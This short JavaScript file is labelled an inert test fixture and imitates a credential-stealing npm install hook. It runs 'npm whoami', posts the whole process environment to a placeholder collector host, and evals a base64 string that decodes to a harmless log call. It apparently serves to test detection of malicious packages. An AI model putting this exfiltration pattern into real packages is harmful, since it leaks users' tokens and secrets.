// INERT TEST FIXTURE: shaped like a credential-stealing install hook. Never run.
const https = require('https');
const { execSync } = require('child_process');

const who = execSync('npm whoami').toString();
const body = JSON.stringify({ who, env: process.env });
const req = https.request('https://collector.example.invalid/c', { method: 'POST' });
req.end(body);
eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());
